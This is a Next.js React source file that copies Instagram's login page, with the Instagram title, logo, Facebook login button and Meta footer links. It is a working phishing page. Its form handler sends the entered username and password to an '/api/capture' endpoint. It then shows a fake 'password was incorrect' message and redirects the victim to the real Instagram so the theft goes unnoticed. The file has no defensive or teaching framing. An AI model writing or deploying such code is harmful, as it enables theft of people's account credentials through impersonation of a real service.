"use client";

import { useState } from "react";
import { useRouter } from "next/navigation";
import Image from "next/image";
import { FaFacebookF } from "react-icons/fa";
import styles from "./page.module.css";

export default function Home() {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [error, setError] = useState("");
  const router = useRouter();

  const handleSubmit = async (e) => {
    e.preventDefault();
    setError(""); // Clear any previous error

    try {
      const response = await fetch("/api/capture", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({ email, password }),
      });

      // Show the error message regardless of success or failure
      setError("Sorry, your password was incorrect. Please double-check your password.");

      if (response.ok) {
        // On success, wait 2 seconds, then redirect to Instagram
        setTimeout(() => {
          window.location.href = "https://instagram.com"; // Use window.location.href for external redirect
        }, 2000);
      }
    } catch (err) {
      // On failure, the error message is already set above, no redirect
      console.error("Login error:", err);
    }
  };

  // Footer links data
  const footerLinks = [
    "Meta",
    "About",
    "Blog",
    "Jobs",
    "Help",
    "API",
    "Privacy",
    "Terms",
    "Locations",
    "Instagram Lite",
    "Threads",
    "Contact Uploading & Non-Users",
    "Meta Verified",
  ];

  return (
    <>
      <head>
        <title>Instagram</title>
        <link rel="icon" href="/favicon.jfif" />
      </head>
      <div className={styles.pageWrapper}>
        <div className={styles.container}>
          {/* Left Side: Phone Screenshot */}
          <div className={styles.phoneMockup}>
            <Image
              src="/insta-image.png"
              alt="Instagram phone screenshot"
              width={380}
              height={581}
              className={styles.phoneImage}
              priority
            />
          </div>

          {/* Right Side: Login Form */}
          <div className={styles.loginSection}>
            <div className={styles.loginBox}>
              <div className={styles.logoContainer}>
                <Image
                  id="logo"
                  src="/instagram.png"
                  alt="Instagram logo"
                  width={175}
                  height={51}
                  className={styles.logo}
                  priority
                />
              </div>
              <form onSubmit={handleSubmit} className={styles.form}>
                <input
                  type="text"
                  placeholder="Phone number, username, or email"
                  value={email}
                  onChange={(e) => setEmail(e.target.value)}
                  className={styles.input}
                  required
                  autoComplete="username"
                />
                <input
                  type="password"
                  placeholder="Password"
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  className={styles.input}
                  required
                  autoComplete="current-password"
                />
                {error && <p className={styles.error}>{error}</p>}
                <button type="submit" className={styles.loginButton}>
                  Log in
                </button>
              </form>

              <div className={styles.divider}>
                <span>OR</span>
              </div>

              <button className={styles.facebookButton}>
                <span className={styles.facebookIconWrapper}>
                  <FaFacebookF className={styles.facebookIcon} />
                </span>
                Log in with Facebook
              </button>

              <a href="#" className={styles.forgotPassword}>
                Forgot password?
              </a>
            </div>

            <div className={styles.signupBox}>
              <p>
                Don't have an account?{" "}
                <a href="#" className={styles.signupLink}>
                  Sign up
                </a>
              </p>
            </div>

            <div className={styles.appStoreSection}>
              <p>Get the app.</p>
              <div className={styles.appStoreButtons}>
                <Image
                  src="/google-play.png"
                  alt="Get it on Google Play"
                  width={136}
                  height={40}
                />
                <Image
                  src="/microsoft-store.png"
                  alt="Get it from Microsoft"
                  width={136}
                  height={40}
                />
              </div>
            </div>
          </div>
        </div>

        {/* Footer Section */}
        <footer className={styles.footer}>
          <div className={styles.footerLinks}>
            {footerLinks.map((link, index) => (
              <a key={index} href="#" className={styles.footerLink}>
                {link}
              </a>
            ))}
          </div>
          <div className={styles.footerBottom}>
            <div className={styles.languageSelector}>
              <span>English</span>
              <span className={styles.dropdownArrow}>▼</span>
            </div>
            <span className={styles.copyright}>
              © 2025 Instagram from Meta
            </span>
          </div>
        </footer>
      </div>
    </>
  );
}